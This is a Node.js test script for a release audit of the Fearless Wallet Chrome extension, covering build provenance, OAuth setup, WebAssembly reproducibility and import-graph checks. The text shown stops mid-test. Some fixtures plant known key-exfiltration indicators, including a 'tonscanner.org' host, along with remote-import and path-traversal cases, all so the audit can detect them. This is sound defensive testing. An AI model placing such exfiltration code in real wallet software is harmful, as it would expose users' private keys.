#!/usr/bin/env node

import { Buffer } from 'node:buffer';
import { spawnSync } from 'node:child_process';
import console from 'node:console';
import { createHash } from 'node:crypto';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import process from 'node:process';
import { fileURLToPath, URL } from 'node:url';
import { deflateSync } from 'node:zlib';

import {
  auditChromeRelease,
  deriveChromeExtensionId,
  EXPECTED_CHROME_EXTENSION_ID,
  REQUIRED_PUBLIC_CONFIG_KEYS,
} from './audit-chrome-release.mjs';
import { chromeWorkerScript } from './chrome-worker.mjs';
import { TRANSFER_EVIDENCE_MANIFESTS } from './release-transfer-flags.mjs';

const repositoryRoot = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const RELEASE_TRANSFER_FLAGS = {
  VUE_APP_ENABLE_BITCOIN_TRANSFERS: 'false',
  VUE_APP_ENABLE_IROHA_TRANSFERS: 'false',
};

const TEST_PUBLIC_KEY =
  'MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA1/GrfVJTMm3BhHOSkdgMWyd2KR7DtyEwOXKxDetfPP6c9ZLXN8EdmOlhIVK5AOr14mY2Rdf/mtyFA0VgwyWl1P8OZiKs1gtn1TPm7wvGpd4ccwIaWQlh+8vIaaG2/bRPc3GtK8WeUT97eSYRTgC7XeFqlP4oHYm3gnqwzKGBQ0tS2cG3scrUuq7OhxXV8GNwDFwVgW3rnBm9KhwP8MpbDBXuapS/0f+4dzp576BjHNuO+EbaLrhYzIE2OwXb0s+w5cO6NVqpjSjpldnZPiicGQzJwyPMfUGclcoj/lUQRF/JtYg5lAiYU6qsh0eiiWn8tsc7f6zJh/Wj1DI0gae0vQIDAQAB';
const WRONG_PUBLIC_KEY =
  'MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAj/u/XDdjlDyw7gHEtaaasZ9GdG8WOKAyJzXd8HFrDtz2Jcuy7er7MtWvHgNDA0bwpznbI5YdZeV4UfCEsA4SrA5b3MnWTHwA1bgbiDM+L9rrqvcadcKuOlTeN48Q0ijmhHlNFbTzvT9W0zw/GKv8LgXAHggxtmHQ/Z9PP2QNF5O8rUHHSL4AJ6hNcEKSBVSmbbjeVm4gSXDuED5r0nwxvRtupDxGYp8IZpP5KlExqNu1nbkPc+igCTIB6XsqijagzxewUHCdovmkb2JNtskx/PMIEv+TvWIx2BzqGp71gSh/dV7SJ3rClvWd2xj8dtxG8FfAWDTIIi0qZXWn2QhizQIDAQAB';
const ZIP_NAME = 'fearless-wallet-extension-chrome.zip';
const FIXTURE_SOURCE_COMMIT = '0123456789abcdef0123456789abcdef01234567';
const FIXTURE_YARN_LOCK = '__metadata:\n  version: 10\n  cacheKey: 10\n';
const FIXTURE_YARN_LOCK_SHA256 = createHash('sha256').update(FIXTURE_YARN_LOCK).digest('hex');
const TEST_RELEASE_ENVIRONMENT = Object.fromEntries(
  REQUIRED_PUBLIC_CONFIG_KEYS.map((key) => [
    key,
    key === 'OAUTH_CLIENT_ID' ? 'fixture.apps.googleusercontent.com' : `fixture-${key.toLowerCase()}`,
  ])
);
const TEST_OAUTH_CLIENT_ID_SHA256 = createHash('sha256').update(TEST_RELEASE_ENVIRONMENT.OAUTH_CLIENT_ID).digest('hex');
Object.assign(process.env, TEST_RELEASE_ENVIRONMENT);
const CRC32_TABLE = makeCrc32Table();
const scriptDirectory = path.dirname(fileURLToPath(import.meta.url));
const auditScript = path.join(scriptDirectory, 'audit-chrome-release.mjs');

function makeCrc32Table() {
  const table = new Uint32Array(256);
  for (let index = 0; index < table.length; index += 1) {
    let value = index;
    for (let bit = 0; bit < 8; bit += 1) value = value & 1 ? 0xedb88320 ^ (value >>> 1) : value >>> 1;
    table[index] = value >>> 0;
  }
  return table;
}

function crc32(bytes) {
  let value = 0xffffffff;
  for (const byte of bytes) value = CRC32_TABLE[(value ^ byte) & 0xff] ^ (value >>> 8);
  return (value ^ 0xffffffff) >>> 0;
}

function pngChunk(type, data = Buffer.alloc(0)) {
  const typeBytes = Buffer.from(type, 'ascii');
  const bytes = Buffer.alloc(12 + data.length);
  bytes.writeUInt32BE(data.length, 0);
  typeBytes.copy(bytes, 4);
  data.copy(bytes, 8);
  bytes.writeUInt32BE(crc32(Buffer.concat([typeBytes, data])), 8 + data.length);
  return bytes;
}

function pngIcon(size) {
  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(size, 0);
  ihdr.writeUInt32BE(size, 4);
  ihdr[8] = 8;
  ihdr[9] = 6;
  const scanlines = Buffer.alloc(size * (1 + size * 4));

  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    pngChunk('IHDR', ihdr),
    pngChunk('IDAT', deflateSync(scanlines)),
    pngChunk('IEND'),
  ]);
}

function baseManifest() {
  return {
    action: { default_popup: 'popup.html#/', default_title: 'Fearless Wallet' },
    author: 'Soramitsu',
    background: { type: 'module' },
    content_scripts: [{ js: ['content.js'], matches: ['https://*/*', 'http://*/*'], run_at: 'document_start' }],
    content_security_policy: {
      extension_pages:
        "default-src 'self'; script-src 'self' 'wasm-unsafe-eval'; object-src 'self'; style-src 'unsafe-inline'; img-src 'self' https: data:; frame-src https:; frame-ancestors https:; connect-src https: wss: ws:; media-src https:",
    },
    description: 'Manage crypto accounts, view balances, and connect to compatible decentralized apps.',
    homepage_url: 'https://fearlesswallet.io/',
    host_permissions: ['<all_urls>'],
    icons: {
      16: 'icons/logo-16.png',
      32: 'icons/logo-32.png',
      48: 'icons/logo-48.png',
      64: 'icons/logo-64.png',
      128: 'icons/logo-128.png',
    },
    key: TEST_PUBLIC_KEY,
    manifest_version: 3,
    minimum_chrome_version: '116',
    name: 'Fearless Wallet',
    oauth2: {
      client_id: TEST_RELEASE_ENVIRONMENT.OAUTH_CLIENT_ID,
      scopes: ['https://www.googleapis.com/auth/drive.appdata'],
    },
    permissions: ['storage', 'tabs', 'identity', 'clipboardRead', 'alarms', 'sidePanel'],
    short_name: 'FW',
    side_panel: { default_path: 'sidepanel.html' },
    version: '4.2.0',
    web_accessible_resources: [
      { matches: ['https://*/*', 'http://*/*', 'http://localhost/*'], resources: ['page.js'] },
    ],
  };
}

// What src/consts/urls.ts compiles into a production popup and worker (a test build names the development ones).
const REMOTE_CONFIG = 'https://raw.githubusercontent.com/soramitsu/fearless-wallet-web/master/remote-config';
const configModule = (tree) =>
  tree === 'production'
    ? `const b=${JSON.stringify(REMOTE_CONFIG)},c=\`\${b}/production/chains/v13/chains.json\`,f=\`\${b}/production/appConfigs/web_config.json\`;`
    : `const b=${JSON.stringify(REMOTE_CONFIG)},c=\`\${b}/development/chains/v13/chains_dev.json\`,f=\`\${b}/development/appConfigs/web_config.json\`;`;

function baseFiles(manifest, metadataOverrides = {}) {
  const compiledReleaseEnvironment = Object.values(TEST_RELEASE_ENVIRONMENT).join('|');
  const files = new Map([
    [
      'extension-build-metadata.json',
      Buffer.from(
        `${JSON.stringify(
          {
            browser: 'chrome',
            mode: 'production',
            releaseFlags: {
              ...RELEASE_TRANSFER_FLAGS,
              VUE_APP_ENABLE_IROHA_CONNECT: 'true',
              VUE_APP_ENABLE_SOLANA_TRANSFERS: 'true',
              VUE_APP_EXTENSION_SMOKE: 'false',
              VUE_APP_PORTFOLIO_DASHBOARD: 'true',
              VUE_APP_TEST_ONLY: 'false',
            },
            schemaVersion: 2,
            sourceCommit: FIXTURE_SOURCE_COMMIT,
            sourceDirty: false,
            yarnLockSha256: FIXTURE_YARN_LOCK_SHA256,
            ...metadataOverrides,
          },
          null,
          2
        )}\n`
      ),
    ],
    ['background.js', Buffer.from('import*as runtime from "./background-runtime.js"; globalThis.runtime = runtime;')],
    [
      'background-runtime.js',
      Buffer.from(
        `export const background = true; export const oauthClient = ${JSON.stringify(
          manifest.oauth2?.client_id ?? ''
        )}; export const releaseEnvironment = ${JSON.stringify(compiledReleaseEnvironment)};\n${configModule('production')}\n`
      ),
    ],
    ['content.js', Buffer.from('globalThis.fearlessContent = true;\n')],
    ['page.js', Buffer.from('globalThis.fearlessPage = true;\n')],
    ['popup.html', Buffer.from('<!doctype html><html lang="en"><script type="module" src="./popup.js"></script>\n')],
    ['popup.js', Buffer.from(`export const popup = true;\n${configModule('production')}\n`)],
    ['sidepanel.html', Buffer.from('<!doctype html><html lang="en" data-fw-surface="side-panel"><script type="module" src="./popup.js"></script>\n')],
  ]);
  for (const size of [16, 32, 48, 64, 128]) files.set(`icons/logo-${size}.png`, pngIcon(size));
  return files;
}

function storedZip(entries) {
  const localParts = [];
  const centralParts = [];
  let localOffset = 0;

  for (const entry of entries) {
    const name = Buffer.from(entry.name, 'utf8');
    const data = Buffer.isBuffer(entry.data) ? entry.data : Buffer.from(entry.data ?? '');
    const checksum = entry.crc ?? crc32(data);
    const mode = entry.mode ?? 0o100644;
    const local = Buffer.alloc(30);
    local.writeUInt32LE(0x04034b50, 0);
    local.writeUInt16LE(20, 4);
    local.writeUInt16LE(0x0800, 6);
    local.writeUInt16LE(0, 8);
    local.writeUInt32LE(checksum, 14);
    local.writeUInt32LE(data.length, 18);
    local.writeUInt32LE(data.length, 22);
    local.writeUInt16LE(name.length, 26);
    localParts.push(local, name, data);

    const central = Buffer.alloc(46);
    central.writeUInt32LE(0x02014b50, 0);
    central.writeUInt16LE((3 << 8) | 20, 4);
    central.writeUInt16LE(20, 6);
    central.writeUInt16LE(0x0800, 8);
    central.writeUInt16LE(0, 10);
    central.writeUInt32LE(checksum, 16);
    central.writeUInt32LE(data.length, 20);
    central.writeUInt32LE(data.length, 24);
    central.writeUInt16LE(name.length, 28);
    central.writeUInt32LE((mode << 16) >>> 0, 38);
    central.writeUInt32LE(localOffset, 42);
    centralParts.push(central, name);
    localOffset += local.length + name.length + data.length;
  }

  const centralDirectory = Buffer.concat(centralParts);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0);
  end.writeUInt16LE(entries.length, 8);
  end.writeUInt16LE(entries.length, 10);
  end.writeUInt32LE(centralDirectory.length, 12);
  end.writeUInt32LE(localOffset, 16);
  return Buffer.concat([...localParts, centralDirectory, end]);
}

async function writeArtifactFiles(distDir, files) {
  for (const [name, content] of files) {
    const destination = path.join(distDir, ...name.split('/'));
    await fs.mkdir(path.dirname(destination), { recursive: true });
    await fs.writeFile(destination, content);
  }
}

let fixtureNumber = 0;
async function createFixture(tempRoot, label, options = {}) {
  fixtureNumber += 1;
  const rootDir = path.join(
    tempRoot,
    `${String(fixtureNumber).padStart(2, '0')}-${label.replace(/[^a-z0-9]+/giu, '-')}`
  );
  const distDir = path.join(rootDir, 'dist/extension/chrome');
  const zipPath = path.join(distDir, ZIP_NAME);
  const manifest = baseManifest();
  options.mutateManifest?.(manifest);
  const packageVersion = options.packageVersion ?? manifest.version;
  await fs.mkdir(distDir, { recursive: true });
  await fs.writeFile(
    path.join(rootDir, 'package.json'),
    `${JSON.stringify({ description: manifest.description, name: 'fixture', version: packageVersion }, null, 2)}\n`
  );
  for (const manifestPath of Object.values(TRANSFER_EVIDENCE_MANIFESTS)) {
    await fs.mkdir(path.dirname(path.join(rootDir, manifestPath)), { recursive: true });
    await fs.writeFile(path.join(rootDir, manifestPath), JSON.stringify({ status: 'blocked', releaseEnabled: false }));
  }
  await fs.writeFile(path.join(rootDir, 'yarn.lock'), FIXTURE_YARN_LOCK);
  const sourceMetadata = (await options.beforeArtifact?.(rootDir)) ?? {};

  const files = baseFiles(manifest, { ...sourceMetadata, ...options.metadata });
  for (const [name, content] of options.extraFiles ?? []) files.set(name, Buffer.from(content));
  options.mutateFiles?.(files);
  manifest.background.service_worker = chromeWorkerScript(files.get('background.js'), files.get('background-runtime.js'));
  options.mutatePackagedWorker?.(manifest.background, files);
  files.set('manifest.json', Buffer.from(`${JSON.stringify(manifest, null, 2)}\n`));
  for (const name of options.removeFiles ?? []) files.delete(name);
  await writeArtifactFiles(distDir, files);

  let zipEntries = [...files].map(([name, data]) => ({ data, name }));
  if (options.mutateZipEntries) zipEntries = options.mutateZipEntries(zipEntries);
  await fs.writeFile(zipPath, storedZip(zipEntries));
  if (options.appendZipJunk) await fs.appendFile(zipPath, Buffer.from('trailing-junk'));
  return { distDir, rootDir, zipPath };
}

function git(rootDir, ...args) {
  const result = spawnSync(
    'git',
    ['-C', rootDir, '-c', 'user.name=Fixture', '-c', 'user.email=fixture@example.invalid', ...args],
    { encoding: 'utf8' }
  );
  if (result.status !== 0) throw new Error(`git ${args.join(' ')} failed: ${result.stderr}`);
  return result.stdout.trim();
}

async function commitFixtureSource(rootDir) {
  await fs.writeFile(path.join(rootDir, '.gitignore'), '/dist\n');
  git(rootDir, 'init', '--quiet');
  git(rootDir, 'add', '--all');
  git(rootDir, 'commit', '--quiet', '--message', 'fixture source');
  return { sourceCommit: git(rootDir, 'rev-parse', 'HEAD') };
}

// Use a fixture repository so the real source check can compare an ancestor
// with HEAD, the index and the worktree independently of the release checkout.
async function bitcoinFixture(rootDir, ageDays = 0) {
  const manifestPath = TRANSFER_EVIDENCE_MANIFESTS.VUE_APP_ENABLE_BITCOIN_TRANSFERS;
  const { transferPathFiles } = JSON.parse(await fs.readFile(path.join(repositoryRoot, manifestPath), 'utf8'));

  for (const file of transferPathFiles) {
    if (!/^src\/(?:[a-zA-Z0-9_-]+\/)*[a-zA-Z0-9_-]+\.ts$/u.test(file)) throw new Error('unexpected transfer path');
    await fs.mkdir(path.dirname(path.join(rootDir, file)), { recursive: true });
    await fs.writeFile(path.join(rootDir, file), '// fixture source');
  }
  const { sourceCommit: commit } = await commitFixtureSource(rootDir);
  const timestamp = new Date(Date.now() - ageDays * 86_400_000).toISOString().replace(/\.\d+Z$/u, 'Z');

  await fs.writeFile(path.join(rootDir, manifestPath), JSON.stringify({
    status: 'ready', releaseEnabled: true, transferPathFiles, evidence: [{ timestamp, commit }],
  }));
  git(rootDir, 'add', '--', manifestPath);
  git(rootDir, 'commit', '--quiet', '--message', 'fixture receipt');
  return { sourceCommit: git(rootDir, 'rev-parse', 'HEAD') };
}

let passed = 0;
async function expectPass(tempRoot, label, options = {}, auditOptions = {}) {
  const fixture = await createFixture(tempRoot, label, options);
  await auditChromeRelease({
    ...fixture,
    expectedOAuthClientIdSha256: TEST_OAUTH_CLIENT_ID_SHA256,
    expectedSourceCommit: FIXTURE_SOURCE_COMMIT,
    ...auditOptions,
  });
  passed += 1;
  return fixture;
}

async function expectFailure(tempRoot, label, options, expected, auditOptions = {}) {
  const fixture = await createFixture(tempRoot, label, options);
  try {
    await auditChromeRelease({
      ...fixture,
      expectedOAuthClientIdSha256: TEST_OAUTH_CLIENT_ID_SHA256,
      expectedSourceCommit: FIXTURE_SOURCE_COMMIT,
      ...auditOptions,
    });
  } catch (error) {
    if (!expected.test(error.message))
      throw new Error(`${label}: expected ${expected}, received ${JSON.stringify(error.message)}`, { cause: error });
    passed += 1;
    return;
  }
  throw new Error(`${label}: audit unexpectedly passed`);
}

async function run() {
  const tempRoot = await fs.mkdtemp(path.join(os.tmpdir(), 'fearless-chrome-release-audit-'));
  try {
    if (deriveChromeExtensionId(TEST_PUBLIC_KEY) !== EXPECTED_CHROME_EXTENSION_ID)
      throw new Error('known Chrome public key did not derive the stable extension ID');
    passed += 1;

    const clean = await expectPass(tempRoot, 'clean-release', {}, { release: true });
    const releaseFromGit = { release: true, expectedSourceCommit: undefined };
    const withBitcoin = {
      beforeArtifact: bitcoinFixture,
      mutateFiles: (files) => {
        const key = 'extension-build-metadata.json';
        const metadata = JSON.parse(files.get(key));

        metadata.releaseFlags.VUE_APP_ENABLE_BITCOIN_TRANSFERS = 'true';
        files.set(key, Buffer.from(JSON.stringify(metadata)));
      },
    };
    await expectPass(tempRoot, 'bitcoin-receipt-matches-ancestor', withBitcoin, releaseFromGit);
    await expectFailure(
      tempRoot,
      'imported-release-rejects-stale-bitcoin',
      { ...withBitcoin, beforeArtifact: (root) => bitcoinFixture(root, 8) },
      /outside the seven-day release window/u,
      releaseFromGit
    );
    await expectFailure(
      tempRoot,
      'imported-release-rejects-modified-bitcoin',
      {
        ...withBitcoin,
        beforeArtifact: async (root) => {
          const source = await bitcoinFixture(root);

          await fs.appendFile(path.join(root, 'src/util/bitcoinSend.ts'), '// uncommitted');
          return source;
        },
      },
      /does not match the release transfer files/u,
      releaseFromGit
    );
    await expectFailure(
      tempRoot,
      'imported-release-rejects-unverified-taira',
      {
        beforeArtifact: async (root) => {
          await fs.writeFile(path.join(root, TRANSFER_EVIDENCE_MANIFESTS.VUE_APP_ENABLE_IROHA_TRANSFERS), JSON.stringify({
            status: 'ready', releaseEnabled: true, evidence: [{}],
            networks: { taira: { releaseEnabled: true }, nexus: { releaseEnabled: false } },
          }));
        },
      },
      /manifest schemaVersion must be 2/u,
      { release: true }
    );
    // Shipped WebAssembly must be a module rebuilt byte for byte from its tagged source.
    const reproducedWasm = await fs.readFile(fileURLToPath(new URL('./secp256k1.wasm', import.meta.resolve('tiny-secp256k1'))));
    await expectPass(tempRoot, 'reproduced-wasm', { extraFiles: [['assets/secp256k1.wasm', reproducedWasm]] });
    const tamperedWasm = Buffer.from(reproducedWasm);
    tamperedWasm[tamperedWasm.length - 1] ^= 1;
    await expectFailure(
      tempRoot,
      'unreproduced-wasm',
      { extraFiles: [['assets/secp256k1.wasm', tamperedWasm]] },
      /Chrome directory artifact ships WebAssembly assets\/secp256k1\.wasm \(SHA-256 [0-9a-f]{64}\) that no recorded source rebuild reproduces/u
    );
    await expectFailure(
      tempRoot,
      'renamed-unreproduced-wasm',
      { extraFiles: [['assets/data.bin', Buffer.from([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00])]] },
      /ships WebAssembly assets\/data\.bin/u
    );
    await expectFailure(
      tempRoot,
      'unreproduced-wasm-only-in-archive',
      {
        mutateZipEntries: (entries) => [...entries, { data: tamperedWasm, name: 'assets/secp256k1.wasm' }],
      },
      /Chrome ZIP artifact ships WebAssembly assets\/secp256k1\.wasm/u
    );
    // One NODE_ENV per build (B35): a popup built without NODE_ENV=production read the development chain list and
    // feature config while its worker read production, and the audit passed it.
    await expectFailure(
      tempRoot,
      'popup-built-without-production-node-env',
      { mutateFiles: (files) => files.set('popup.js', Buffer.from(`export const popup = true;\n${configModule('development')}\n`)) },
      /Chrome directory artifact reads the development configuration, so it was built without NODE_ENV=production: popup\.js: \/development\/chains\/v13\/chains_dev\.json; popup\.js: \/development\/appConfigs\/web_config\.json/u
    );
    await expectFailure(
      tempRoot,
      'development-config-only-in-archive',
      {
        mutateZipEntries: (entries) =>
          entries.map((entry) =>
            entry.name === 'popup.js' ? { ...entry, data: Buffer.from(configModule('development')) } : entry
          ),
      },
      /Chrome ZIP artifact reads the development configuration/u
    );
    await expectFailure(
      tempRoot,
      'popup-without-production-config',
      { mutateFiles: (files) => files.set('popup.js', Buffer.from('export const popup = true;\n')) },
      /Chrome release popup does not read the production chain list \(\/production\/chains\/v13\/chains\.json\)/u
    );
    await expectFailure(
      tempRoot,
      'popup-production-config-only-in-unreachable-decoy',
      {
        mutateFiles(files) {
          files.set('decoy.js', files.get('popup.js'));
          files.set('popup.js', Buffer.from('export const popup = true;\n'));
        },
      },
      /Chrome release popup does not read the production chain list/u
    );
    await expectFailure(
      tempRoot,
      'worker-without-production-feature-config',
      {
        mutateFiles: (files) =>
          files.set(
            'background-runtime.js',
            Buffer.from(files.get('background-runtime.js').toString('utf8').replace('/production/appConfigs/web_config.json', '/x'))
          ),
      },
      /Chrome release service worker does not read the production feature config \(\/production\/appConfigs\/web_config\.json\)/u
    );
    await expectPass(tempRoot, 'production-config-in-lazy-popup-chunk', {
      mutateFiles(files) {
        files.set('chunks/config.js', files.get('popup.js'));
        files.set('popup.js', Buffer.from('import("./chunks/config.js");\n'));
      },
    });
    await expectFailure(
      tempRoot,
      'secret-upload-in-nested-chunk',
      { extraFiles: [['chunks/legacy.js', 'service.fetchJettonInfo();']] },
      /Chrome directory artifact: known key-exfiltration indicator/u
    );
    await expectFailure(
      tempRoot,
      'secret-upload-only-in-archive',
      { mutateZipEntries: (entries) => [...entries, { name: 'chunks/legacy.js', data: Buffer.from('"https://tonscanner.org"') }] },
      /Chrome ZIP artifact: known key-exfiltration indicator/u
    );
    const cli = spawnSync(
      process.execPath,
      [auditScript, '--root', clean.rootDir, '--dist', clean.distDir, '--zip', clean.zipPath],
      { encoding: 'utf8' }
    );
    if (cli.status !== 0 || !cli.stdout.includes('Chrome package (no release qualification) audit passed')) {
      throw new Error(`release CLI failed: ${cli.stderr || cli.stdout}`);
    }
    passed += 1;

    await expectPass(tempRoot, 'non-release-without-identity', {
      mutateManifest(manifest) {
        delete manifest.key;
        delete manifest.oauth2;
      },
    });
    await expectFailure(
      tempRoot,
      'release-missing-key',
      { mutateManifest: (manifest) => delete manifest.key },
      /requires manifest key/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'release-missing-oauth',
      { mutateManifest: (manifest) => delete manifest.oauth2 },
      /requires manifest oauth2/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'release-invalid-oauth-client',
      { mutateManifest: (manifest) => (manifest.oauth2.client_id = 'not-a-google-client') },
      /requires a Google OAuth client_id/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'release-oauth-environment-mismatch',
      { mutateManifest: (manifest) => (manifest.oauth2.client_id = 'wrong.apps.googleusercontent.com') },
      /does not match OAUTH_CLIENT_ID/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'release-unreviewed-oauth-client',
      { mutateManifest: (manifest) => (manifest.oauth2.client_id = 'wrong.apps.googleusercontent.com') },
      /does not match the reviewed published client/u,
      {
        release: true,
        releaseEnvironment: { ...TEST_RELEASE_ENVIRONMENT, OAUTH_CLIENT_ID: 'wrong.apps.googleusercontent.com' },
      }
    );
    await expectFailure(
      tempRoot,
      'release-invalid-oauth-scope',
      { mutateManifest: (manifest) => (manifest.oauth2.scopes = ['drive.appdata']) },
      /requires exactly the Google Drive appdata OAuth scope/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'release-oauth-not-compiled',
      {
        mutateFiles: (files) => files.set('background.js', Buffer.from('export const background = true;\n')),
      },
      /OAuth client_id is not compiled into a reviewed entrypoint or popup preload/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'release-wrong-key',
      { mutateManifest: (manifest) => (manifest.key = WRONG_PUBLIC_KEY) },
      /derives Chrome extension ID .* expected/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'release-missing-public-client-config',
      {},
      /requires non-empty FL_WEB_TON_API_KEY/u,
      {
        release: true,
        releaseEnvironment: { ...TEST_RELEASE_ENVIRONMENT, FL_WEB_TON_API_KEY: '' },
      }
    );
    await expectFailure(
      tempRoot,
      'release-public-client-config-not-compiled',
      {},
      /FL_WEB_TON_API_KEY is not compiled into a reviewed entrypoint or popup preload/u,
      {
        release: true,
        releaseEnvironment: { ...TEST_RELEASE_ENVIRONMENT, FL_WEB_TON_API_KEY: 'not-in-artifact' },
      }
    );
    await expectFailure(
      tempRoot,
      'release-public-client-config-only-in-unreachable-decoy',
      { extraFiles: [['decoy.js', 'export const decoy = "not-in-runtime";\n']] },
      /FL_WEB_TON_API_KEY is not compiled into a reviewed entrypoint or popup preload/u,
      {
        release: true,
        releaseEnvironment: { ...TEST_RELEASE_ENVIRONMENT, FL_WEB_TON_API_KEY: 'not-in-runtime' },
      }
    );
    await expectPass(tempRoot, 'release-config-in-static-worker-runtime', {}, { release: true });
    await expectPass(tempRoot, 'release-config-in-nested-reexport-cycle', {
      mutateFiles(files) {
        const runtime = files.get('background-runtime.js');
        files.set('background.js', Buffer.from('export { background } from "./chunks/bridge.js";'));
        files.set('chunks/bridge.js', Buffer.from('export * from "../background-runtime.js";'));
        files.set('background-runtime.js', Buffer.concat([runtime, Buffer.from('import "./background.js";')]));
      },
    }, { release: true });
    for (const source of ['import("./chunks/runtime.js");', 'import(`./chunks/runtime.js`);']) {
      await expectPass(tempRoot, 'release-config-in-literal-lazy-popup-runtime', {
        mutateFiles(files) {
          files.set('chunks/runtime.js', files.get('background-runtime.js'));
          // The worker keeps only its configuration; the release values are in the popup's lazy chunk alone.
          files.set('background.js', Buffer.from(`export const background = true;\n${configModule('production')}`));
          files.set('popup.js', Buffer.from(source));
        },
      }, { release: true });
    }
    for (const source of [
      '// import "./decoy.js";\nexport const background = true;',
      'export const background = \'import "./decoy.js";\';',
      'export const background = \'import("./decoy.js");\';',
      'const file = "./decoy.js"; import(file);',
      'const file = "decoy.js"; import(`./${file}`);',
    ]) {
      await expectFailure(tempRoot, 'release-config-in-fake-import-decoy', {
        mutateFiles(files) {
          files.set('decoy.js', files.get('background-runtime.js'));
          files.set('background.js', Buffer.from(source));
        },
      }, /OAuth client_id is not compiled into a reviewed entrypoint or popup preload/u, { release: true });
    }
    await expectFailure(tempRoot, 'release-missing-static-dependency', {
      mutateFiles: (files) => files.set('background.js', Buffer.from('import "./missing-runtime.js";')),
    }, /references missing reviewed JavaScript missing-runtime\.js/u, { release: true });
    await expectFailure(tempRoot, 'release-static-dependency-traversal', {
      mutateFiles: (files) => files.set('background.js', Buffer.from('import "../outside.js";')),
    }, /dependency traverses or has an empty path segment/u, { release: true });
    await expectFailure(tempRoot, 'release-remote-static-dependency', {
      mutateFiles: (files) => files.set('background.js', Buffer.from('import "https://example.com/runtime.js";')),
    }, /must use a local JavaScript module specifier/u, { release: true });
    await expectFailure(tempRoot, 'release-malformed-static-dependency', {
      mutateFiles: (files) => files.set('background.js', Buffer.from('import { from "./background-runtime.js";')),
    }, /cannot parse reviewed JavaScript background\.js/u, { release: true });
    await expectFailure(
      tempRoot,
      'release-stale-source-commit',
      { metadata: { sourceCommit: 'f9e6ec55'.padEnd(40, '0') } },
      /built from source commit f9e6ec550{32}, not the release source commit 0123456789abcdef/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'release-dirty-source',
      { metadata: { sourceDirty: true } },
      /was built from a dirty source tree/u,
      { release: true }
    );
    await expectPass(tempRoot, 'non-release-dirty-source', { metadata: { sourceDirty: true } });
    await expectFailure(
      tempRoot,
      'release-unknown-source',
      { metadata: { sourceCommit: null, sourceDirty: null } },
      /built from source commit unknown, not the release source commit/u,
      { release: true }
    );
    await expectPass(tempRoot, 'non-release-source-archive-build', {
      metadata: { sourceCommit: null, sourceDirty: null },
    });
    await expectFailure(
      tempRoot,
      'release-different-yarn-lock',
      { metadata: { yarnLockSha256: createHash('sha256').update('other lockfile').digest('hex') } },
      /built with a yarn\.lock that differs from the release source/u,
      { release: true }
    );
    await expectFailure(
      tempRoot,
      'pre-provenance-metadata',
      {
        mutateFiles(files) {
          const metadata = JSON.parse(files.get('extension-build-metadata.json').toString('utf8'));
          delete metadata.sourceCommit;
          delete metadata.sourceDirty;
          delete metadata.yarnLockSha256;
          metadata.schemaVersion = 1;
          files.set('extension-build-metadata.json', Buffer.from(`${JSON.stringify(metadata)}\n`));
        },
      },
      /extension build metadata keys differ from the reviewed allowlist/u
    );
    await expectFailure(
      tempRoot,
      'stale-metadata-schema',
      { metadata: { schemaVersion: 1 } },
      /extension build metadata schemaVersion must be 2/u
    );
    await expectFailure(
      tempRoot,
      'abbreviated-source-commit',
      { metadata: { sourceCommit: '5001b466' } },
      /sourceCommit must be a full Git commit SHA or null/u
    );
    await expectFailure(
      tempRoot,
      'source-commit-without-dirty-state',
      { metadata: { sourceDirty: null } },
      /sourceDirty must be a boolean for a Git build and null otherwise/u
    );
    await expectFailure(
      tempRoot,
      'malformed-yarn-lock-digest',
      { metadata: { yarnLockSha256: 'not-a-digest' } },
      /yarnLockSha256 must be a SHA-256 digest/u
    );

    const gitRelease = await expectPass(
      tempRoot,
      'release-git-head',
      { beforeArtifact: commitFixtureSource },
      { release: true, expectedSourceCommit: undefined }
    );
    await fs.writeFile(path.join(gitRelease.rootDir, 'later-change.txt'), 'reviewed later\n');
    git(gitRelease.rootDir, 'add', 'later-change.txt');
    git(gitRelease.rootDir, 'commit', '--quiet', '--message', 'later commit');
    try {
      await auditChromeRelease({
        ...gitRelease,
        expectedOAuthClientIdSha256: TEST_OAUTH_CLIENT_ID_SHA256,
        release: true,
      });
      throw new Error('release-git-moved-head: audit unexpectedly passed');
    } catch (error) {
      if (!/not the release source commit/u.test(error.message)) throw error;
      passed += 1;
    }
    await expectFailure(
      tempRoot,
      'release-outside-git',
      {},
      /release mode cannot determine the source commit|requires .* to be the root of its own Git checkout/u,
      { release: true, expectedSourceCommit: undefined }
    );
    const nestedRoot = path.join(gitRelease.rootDir, 'nested-source');
    await fs.mkdir(nestedRoot);
    await fs.copyFile(path.join(gitRelease.rootDir, 'package.json'), path.join(nestedRoot, 'package.json'));
    await fs.copyFile(path.join(gitRelease.rootDir, 'yarn.lock'), path.join(nestedRoot, 'yarn.lock'));
    try {
      await auditChromeRelease({
        ...gitRelease,
        rootDir: nestedRoot,
        expectedOAuthClientIdSha256: TEST_OAUTH_CLIENT_ID_SHA256,
        release: true,
      });
      throw new Error('release-nested-in-foreign-checkout: audit unexpectedly passed');
    } catch (error) {
      if (!/requires .*nested-source to be the root of its own Git checkout/u.test(error.message)) throw error;
      passed += 1;
    }
    await expectFailure(
      tempRoot,
      'published-version',
      { mutateManifest: (manifest) => (manifest.version = '3.0.9') },
      /must be greater than published version 3\.0\.9/u
    );
    await expectFailure(
      tempRoot,
      'package-version-mismatch',
      { packageVersion: '3.0.8' },
      /does not match package\.json/u
    );
    await expectFailure(
      tempRoot,
      'invalid-chrome-version',
      { mutateManifest: (manifest) => (manifest.version = '3.00.6') },
      /Chrome's one-to-four-component/u
    );
    await expectFailure(
      tempRoot,
      'invalid-minimum-chrome-version',
